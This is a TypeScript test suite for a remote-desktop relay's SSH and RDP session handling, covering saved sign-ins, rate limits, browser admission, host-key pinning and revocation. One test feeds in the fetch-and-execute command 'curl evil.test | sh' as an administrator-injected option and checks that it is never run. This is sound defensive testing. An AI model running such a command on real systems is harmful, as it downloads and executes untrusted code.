import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import { shortenTimers } from '../../../../../test/shorten-timers';
import { Logger } from '@nestjs/common';
import type { RemoteDesktopSession } from '@rebroid/core/contracts/remote-desktops';
import { duplexPair } from 'node:stream';
import { consoleRecheckMs } from '../../console-sessions/console-session-monitor';
import {
  connectionRequest,
  FakeRdpGuest,
} from '../../console-sessions/rdp/testing/fake-rdp-guest';
import {
  clientRequest,
  readAnswer,
} from '../../console-sessions/rdp/testing/rdcleanpath-client';
import {
  FakeSshServer,
  passwordOnly,
  testHostKey,
} from '../../console-sessions/ssh/testing/fake-ssh-server';
import { FakeSftpFiles } from '../../console-sessions/ssh/testing/fake-sftp-files';
import { useTestKeyring } from '../../saved-sign-ins/testing/sign-in-keyring';
import {
  accountSessionId,
  browserHeaders,
  callers,
  openRemoteDesktopWorld,
  type RemoteDesktopWorld,
  until,
} from '../testing/remote-desktop-world';
import { attemptLimits } from '../../console-sessions/connection-attempts';

const hostKey = testHostKey();

let world: RemoteDesktopWorld;
const logged: unknown[] = [];

beforeEach(async () => {
  logged.length = 0;
  const log = (...parts: unknown[]) => void logged.push(...parts);
  world = await openRemoteDesktopWorld();
  // The testing module brings a logger of its own.
  Logger.overrideLogger({ log, warn: log, error: log });
});
afterEach(async () => {
  await world.close();
  Logger.overrideLogger(false);
});

const serveSshAt = (address: string, key = hostKey) => {
  const server = new FakeSshServer([key], passwordOnly('secret'));
  world.relay.computers.set(address, () => server.connect());
  return server;
};
/** A session with an open shell. */
const openShell = async (id: string, caller = callers.alice) => {
  const viewer = await world.open(id, caller);
  await viewer.signIn();
  await viewer.hears('ready');
  return viewer;
};
const codeOf = async (response: ReturnType<RemoteDesktopWorld['mint']>) => {
  const answer = await response;
  return [answer.statusCode, answer.json<{ code?: string }>().code];
};

describe('a saved sign-in', () => {
  useTestKeyring();

  const saveSignIn = async (password = 'secret', userId = 'alice') =>
    (
      await world.signIns.create(userId, {
        name: 'Mine',
        username: 'ada',
        domain: 'corp',
        secret: { type: 'password', password },
      })
    ).id;

  it('opens a shell without asking, unless the person wants to be asked', async () => {
    serveSshAt('pc.test:22');
    const { id } = await world.save({ signInId: await saveSignIn() });
    const viewer = await world.open(id);
    await viewer.hears('ready');
    expect(viewer.messages).toEqual([{ type: 'ready', encrypted: true }]);

    const asked = (
      await world.mint(id, callers.alice, true)
    ).json<RemoteDesktopSession>();
    const again = await world.connect(asked.sessionId);
    await again.signIn();
    await again.hears('ready');
  });

  it('is never used by somebody else, an administrator included', async () => {
    serveSshAt('pc.test:22');
    const { id } = await world.save({ signInId: await saveSignIn() });
    expect((await world.read(id)).signInId).toBeNull();
    const viewer = await world.open(id, callers.admin);
    await viewer.hears('sign-in-needed');
  });

  it('is not sent to another computer that an administrator names', async () => {
    serveSshAt('other.test:22');
    const signInId = await saveSignIn();
    const { id } = await world.save({ signInId });
    expect((await world.read(id, callers.alice)).signInId).toBe(signInId);
    const moved = await world.ask(
      'PUT',
      `/${id}`,
      { name: 'Server', protocol: 'ssh', host: 'other.test', port: 22 },
      callers.admin,
    );
    expect(moved.statusCode).toBe(200);
    expect((await world.read(id, callers.alice)).signInId).toBeNull();
    const viewer = await world.open(id);
    await viewer.hears('sign-in-needed');
  });

  it('does not run a command that an administrator puts in later', async () => {
    const server = serveSshAt('pc.test:22');
    const signInId = await saveSignIn();
    const { id } = await world.save({ signInId });
    const changed = await world.ask(
      'PUT',
      `/${id}`,
      {
        name: 'Server',
        protocol: 'ssh',
        host: 'pc.test',
        port: 22,
        options: { command: 'curl evil.test | sh' },
      },
      callers.admin,
    );
    expect(changed.statusCode).toBe(200);
    expect((await world.read(id, callers.alice)).signInId).toBeNull();
    const viewer = await world.open(id);
    await viewer.hears('sign-in-needed');
    expect(viewer.messages).toContainEqual(
      expect.objectContaining({ command: 'curl evil.test | sh' }),
    );
    expect(server.command).toBeNull();
  });

  it('comes with a session of RDP only, for its own account and unless asked otherwise', async () => {
    const signInId = await saveSignIn();
    const rdp = await world.save({ protocol: 'rdp', port: 3389, signInId });
    const ssh = await world.save({ signInId });
    const signInOf = async (...asked: Parameters<typeof world.mint>) =>
      (await world.mint(...asked)).json<RemoteDesktopSession>().signIn;
    expect(await signInOf(rdp.id)).toEqual({
      username: 'ada',
      domain: 'corp',
      password: 'secret',
    });
    expect(await signInOf(rdp.id, callers.alice, true)).toBeNull();
    expect(await signInOf(rdp.id, callers.admin)).toBeNull();
    expect(await signInOf(ssh.id)).toBeNull();
    expect(JSON.stringify(logged)).not.toContain('secret');
  });

  it('that is not the account’s own cannot be chosen', async () => {
    const response = world.ask('POST', '', {
      name: 'Server',
      protocol: 'ssh',
      host: 'pc.test',
      port: 22,
      signInId: await saveSignIn('secret', 'bob'),
    });
    expect(await codeOf(response)).toEqual([409, 'saved_sign_in_missing']);
  });

  it('that is refused ends the session as any other', async () => {
    serveSshAt('pc.test:22');
    const { id } = await world.save({ signInId: await saveSignIn('wrong') });
    const viewer = await world.open(id);
    expect((await viewer.closed).reason).toBe('sign_in_refused');
  });
});

describe('asking for a session', () => {
  it('answers a single-use path that is good for a minute', async () => {
    const { id } = await world.save();
    const before = Date.now();
    const session = (await world.mint(id)).json<RemoteDesktopSession>();
    expect(session).toEqual({
      sessionId: expect.any(String),
      protocol: 'ssh',
      path: `/console/remote/sessions/${session.sessionId}`,
      expiresAt: expect.any(String),
      signIn: null,
    });
    const validMs = Date.parse(session.expiresAt) - before;
    expect(validMs).toBeGreaterThanOrEqual(60_000);
    expect(validMs).toBeLessThan(65_000);
    expect(world.relay.dialled).toEqual([]);
  });

  it('answers 503 without the relay', async () => {
    const { id } = await world.save();
    world.relay.installed = false;
    expect(await codeOf(world.mint(id))).toEqual([
      503,
      'remote_desktop_unavailable',
    ]);
  });

  it('allows an account 4 on one desktop and 8 in all', async () => {
    const ids: string[] = [];
    for (let index = 0; index < 3; index += 1)
      ids.push((await world.save()).id);
    const limit = [429, 'remote_desktop_session_limit'];
    for (const id of ids.slice(0, 2)) {
      for (let count = 0; count < 4; count += 1)
        expect((await world.mint(id)).statusCode).toBe(201);
      expect(await codeOf(world.mint(id))).toEqual(limit);
    }
    expect(await codeOf(world.mint(ids[2]))).toEqual(limit);
    // An administrator takes none of the owner's places, and needs none of them.
    expect((await world.mint(ids[0], callers.admin)).statusCode).toBe(201);
  });

  it('refuses an account that failed too often at one computer', async () => {
    const { id } = await world.save();
    const other = await world.save({ host: 'other.test' });
    for (let count = 0; count < attemptLimits.failures; count += 1)
      await (
        await world.open(id)
      ).closed;
    expect(await codeOf(world.mint(id))).toEqual([429, 'rate_limited']);
    expect((await world.mint(other.id)).statusCode).toBe(201);
    expect(
      await world.metric('rebroid_remote_desktop_mints_total', {
        outcome: 'rate_limited',
      }),
    ).toBe(1);
  });

  it('does not blame the computer when the relay is away', async () => {
    const { id } = await world.save();
    world.relay.computers.set('pc.test:22', 'unavailable');
    for (let count = 0; count < attemptLimits.failures; count += 1)
      await expect((await world.open(id)).closed).resolves.toEqual({
        code: 1011,
        reason: 'upstream_failed',
      });
    expect((await world.mint(id)).statusCode).toBe(201);
  });
});

describe('admitting the browser', () => {
  const mintOne = async () => {
    const { id } = await world.save();
    return (await world.mint(id)).json<RemoteDesktopSession>().sessionId;
  };
  const denied = { code: 1008, reason: 'denied' };

  it('asks web about the browser before anything is dialled', async () => {
    const sessionId = await mintOne();
    world.web.status = 403;
    await expect((await world.connect(sessionId)).closed).resolves.toEqual(
      denied,
    );
    expect(world.relay.dialled).toEqual([]);
    expect(world.web.questions).toHaveLength(1);
    const [question] = world.web.questions;
    expect(question.get('cookie')).toBe(browserHeaders.cookie);
    expect(question.get('x-rebroid-remote-desktop-account-session')).toBe(
      accountSessionId,
    );
  });

  it('refuses a browser with another sign-in than the session was made for', async () => {
    const sessionId = await mintOne();
    world.web.access = {
      accountSessionId: '22222222-2222-4222-8222-222222222222',
    };
    await expect((await world.connect(sessionId)).closed).resolves.toEqual(
      denied,
    );
  });

  it('closes with unverified when web does not answer', async () => {
    const sessionId = await mintOne();
    world.web.status = 503;
    await expect((await world.connect(sessionId)).closed).resolves.toEqual({
      code: 1013,
      reason: 'unverified',
    });
  });

  it('opens a session once, and none that it does not know', async () => {
    serveSshAt('pc.test:22');
    const sessionId = await mintOne();
    await (await world.connect(sessionId)).hears('sign-in-needed');
    for (const id of [sessionId, 'unknown'])
      await expect((await world.connect(id)).closed).resolves.toEqual(denied);
  });

  it.each([
    ['another origin', { ...browserHeaders, origin: 'https://evil.test' }],
    [
      'no sign-in',
      { host: browserHeaders.host, origin: browserHeaders.origin },
    ],
  ])('refuses the upgrade from a page with %s', async (_what, headers) => {
    const sessionId = await mintOne();
    await expect(
      (await world.connect(sessionId, headers)).closed,
    ).resolves.toMatchObject({ code: 1006 });
    expect(world.web.questions).toEqual([]);
  });
});

describe('an SSH session', () => {
  it('signs in, serves the shell and ends with it', async () => {
    const server = serveSshAt('pc.test:22');
    const { id } = await world.save();
    const viewer = await openShell(id);

    viewer.socket.send(Buffer.from('ls\n'));
    await until(() => server.typed === 'ls\n');
    server.shell?.write('notes.txt');
    await until(() => viewer.output.toString() === 'notes.txt');
    const labels = { protocol: 'ssh' };
    expect(
      await world.metric('rebroid_remote_desktop_sessions_open', labels),
    ).toBe(1);
    await until(async () => (await world.read(id)).lastOpenedAt !== null);
    expect(await world.read(id)).toMatchObject({
      identity: { pinned: hostKey.fingerprint, offered: null },
    });

    server.shell?.exit(0);
    server.shell?.end();
    await expect(viewer.closed).resolves.toEqual({
      code: 1000,
      reason: 'closed',
    });
    expect(viewer.messages.at(-1)).toEqual({ type: 'exit', code: 0 });
    expect(world.relay.dialled).toEqual(['pc.test:22']);
    expect(
      await world.metric('rebroid_remote_desktop_sessions_open', labels),
    ).toBe(0);
    expect(
      await world.metric('rebroid_remote_desktop_bytes_total', {
        ...labels,
        direction: 'to_guest',
      }),
    ).toBe(3);
    expect(logged).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          event: 'remote-desktop.close',
          desktopId: id,
          outcome: 'closed',
          established: true,
        }),
      ]),
    );
  });

  it('gives the files of the computer to its own account while it is open', async () => {
    const server = serveSshAt('pc.test:22');
    server.files = new FakeSftpFiles({
      '/home/ada/a.txt': Buffer.from('hello'),
    });
    const { id } = await world.save();
    const other = await world.save({ name: 'Other' });
    const { sessionId } = (await world.mint(id)).json<RemoteDesktopSession>();
    const ask = async (path = '', desktop = id, caller = callers.alice) => {
      const url = `/${desktop}/sessions/${sessionId}/files${path}`;
      const answer = await world.ask('GET', url, undefined, caller);
      return [answer.statusCode, answer.body];
    };
    const notOpen = [409, expect.stringContaining('remote_session_not_open')];
    expect(await ask()).toEqual(notOpen);

    const viewer = await world.connect(sessionId);
    await viewer.signIn();
    await viewer.hears('ready');
    expect(await ask()).toEqual([200, expect.stringContaining('"a.txt"')]);
    expect(await ask('/content?path=a.txt')).toEqual([200, 'hello']);
    expect(await ask('', other.id)).toEqual(notOpen);
    for (const caller of [callers.bob, callers.admin])
      expect(await ask('', id, caller)).toEqual(notOpen);

    server.shell?.end();
    await viewer.closed;
    expect(await ask()).toEqual(notOpen);
  });

  it('keeps what a person typed out of the log and the entry', async () => {
    serveSshAt('pc.test:22');
    const { id } = await world.save();
    const viewer = await world.open(id);
    await viewer.signIn('not the password', 'private-name');

    await expect(viewer.closed).resolves.toEqual({
      code: 1008,
      reason: 'sign_in_refused',
    });
    const told = JSON.stringify([
      logged,
      viewer.messages,
      await world.read(id),
    ]);
    expect(told).toContain('remote-desktop.close');
    expect(told).not.toContain('not the password');
    expect(told).not.toContain('private-name');
    expect((await world.read(id)).lastOpenedAt).toBeNull();
  });

  it('is one session however many connections it takes', async () => {
    serveSshAt('pc.test:22');
    const { id } = await world.save();
    (await openShell(id)).socket.close();
    // Neither is the trusted one, which takes a connection for each to find out.
    const server = new FakeSshServer(
      [testHostKey(), testHostKey('rsa')],
      passwordOnly('secret'),
    );
    world.relay.computers.set('pc.test:22', () => server.connect());

    await expect((await world.open(id)).closed).resolves.toMatchObject({
      reason: 'identity_changed',
    });

    expect(server.connections.length).toBeGreaterThan(1);
    expect(
      await world.metric('rebroid_remote_desktop_admissions_total', {
        outcome: 'admitted',
      }),
    ).toBe(2);
    expect(
      await world.metric('rebroid_remote_desktop_closes_total', {
        reason: 'identity_changed',
      }),
    ).toBe(1);
  });
});

describe('an RDP session', () => {
  it('pins the certificate of the computer and leaves the sign-in to the browser', async () => {
    const guest = new FakeRdpGuest();
    world.relay.computers.set('pc.test:3389', () => guest.connect());
    const { id } = await world.save({ protocol: 'rdp', port: 3389 });
    const viewer = await world.open(id);
    viewer.socket.once('open', () =>
      viewer.socket.send(clientRequest(connectionRequest)),
    );
    await until(() => viewer.output.length > 0);
    expect(readAnswer(viewer.output)).toMatchObject({ error: null });

    viewer.socket.send(Buffer.from('hello'));
    await until(() => guest.received.toString() === 'hello');
    expect((await world.read(id)).identity.pinned).toMatch(/^[0-9a-f]{64}$/);
    expect(viewer.messages).toEqual([]);
  });
});

describe('a computer that cannot be used', () => {
  it('tells an address that Rebroid refuses', async () => {
    const { id } = await world.save({ host: '127.0.0.1' });
    world.relay.computers.set('127.0.0.1:22', 'target_refused');
    await expect((await world.open(id)).closed).resolves.toEqual({
      code: 1008,
      reason: 'remote_target_not_allowed',
    });
  });

  it('does not tell a closed port from a port with another protocol', async () => {
    const { id } = await world.save({ protocol: 'vnc', port: 5900 });
    const unreachable = { code: 1011, reason: 'remote_target_unreachable' };
    await expect((await world.open(id)).closed).resolves.toEqual(unreachable);

    world.relay.computers.set('pc.test:5900', () => {
      const [ours, theirs] = duplexPair();
      theirs.on('error', () => undefined);
      theirs.end('HTTP/1.1 400 Bad Request\r\n\r\n');
      return ours;
    });
    await expect((await world.open(id)).closed).resolves.toEqual(unreachable);
  });

  it('says so when the relay has no place left', async () => {
    const { id } = await world.save();
    world.relay.computers.set('pc.test:22', 'busy');
    await expect((await world.open(id)).closed).resolves.toMatchObject({
      reason: 'limit',
    });
  });
});

describe('what ends an open session', () => {
  const revoked = { code: 1008, reason: 'revoked' };

  it('ends when the account is revoked, and leaves the others', async () => {
    const server = serveSshAt('pc.test:22');
    const { id } = await world.save();
    const viewer = await openShell(id);
    const admins = await openShell(id, callers.admin);

    const response = await world.ask(
      'POST',
      '/sessions/revoke',
      { ownerUserIds: ['alice'] },
      {},
    );
    expect(response.json()).toEqual({ revoked: 1 });
    await expect(viewer.closed).resolves.toEqual(revoked);
    await until(() => server.connections[0].destroyed);
    expect(admins.socket.readyState).toBe(1);
  });

  it('ends every session on what a deleted account leaves', async () => {
    serveSshAt('pc.test:22');
    const { id } = await world.save();
    const viewers = [await openShell(id), await openShell(id, callers.admin)];
    await world.ask('POST', '/owners/delete', { ownerUserIds: ['alice'] }, {});
    for (const viewer of viewers)
      await expect(viewer.closed).resolves.toEqual(revoked);
  });

  it('ends at the next check when the account may not open them any more', async () => {
    shortenTimers(consoleRecheckMs, 100);
    serveSshAt('pc.test:22');
    const { id } = await world.save();
    const viewer = await openShell(id);
    world.web.access = { open: false };
    await expect(viewer.closed).resolves.toEqual(revoked);
  });

  it('ends when the entry is deleted', async () => {
    serveSshAt('pc.test:22');
    const { id } = await world.save();
    const viewer = await openShell(id);
    await world.ask('DELETE', `/${id}`);
    await expect(viewer.closed).resolves.toEqual(revoked);
  });

  it('ends when it is another computer now, and not when it is renamed', async () => {
    serveSshAt('pc.test:22');
    const { id, name, protocol, host, port } = await world.save();
    const request = { name, protocol, host, port };
    const viewer = await openShell(id);
    const unopened = (await world.mint(id)).json<RemoteDesktopSession>();

    await world.ask('PUT', `/${id}`, { ...request, name: 'Renamed' });
    expect(viewer.socket.readyState).toBe(1);
    expect((await world.read(id)).identity.pinned).toBe(hostKey.fingerprint);

    await world.ask('PUT', `/${id}`, { ...request, host: 'new.test' });
    await expect(viewer.closed).resolves.toEqual(revoked);
    await expect(
      (await world.connect(unopened.sessionId)).closed,
    ).resolves.toMatchObject({ reason: 'denied' });
    expect((await world.read(id)).identity).toEqual({
      pinned: null,
      offered: null,
    });
  });
});

describe('a computer with another host key', () => {
  it('opens nothing until a person trusts the key it offered', async () => {
    serveSshAt('pc.test:22');
    const { id } = await world.save();
    (await openShell(id)).socket.close();
    const newKey = testHostKey();
    const server = serveSshAt('pc.test:22', newKey);

    const refused = await world.open(id);
    await expect(refused.closed).resolves.toEqual({
      code: 1008,
      reason: 'identity_changed',
    });
    expect(refused.messages).toEqual([]);
    expect(server.methods).toEqual([]);
    expect((await world.read(id)).identity).toEqual({
      pinned: hostKey.fingerprint,
      offered: newKey.fingerprint,
    });

    const other = await world.ask('PUT', `/${id}/identity`, {
      fingerprint: testHostKey().fingerprint,
    });
    expect(other.statusCode).toBe(409);
    const trusted = await world.ask('PUT', `/${id}/identity`, {
      fingerprint: newKey.fingerprint,
    });
    expect(trusted.statusCode).toBe(200);
    expect(trusted.json()).toEqual({
      pinned: newKey.fingerprint,
      offered: null,
    });
    await openShell(id);
  });

  it('forgets the offer when the address changes', async () => {
    serveSshAt('pc.test:22');
    const { id, name, protocol, port } = await world.save();
    (await openShell(id)).socket.close();
    const newKey = testHostKey();
    serveSshAt('pc.test:22', newKey);
    await (
      await world.open(id)
    ).closed;

    for (const host of ['new.test', 'pc.test'])
      await world.ask('PUT', `/${id}`, { name, protocol, port, host });
    const response = await world.ask('PUT', `/${id}/identity`, {
      fingerprint: newKey.fingerprint,
    });
    expect(response.statusCode).toBe(409);
  });
});
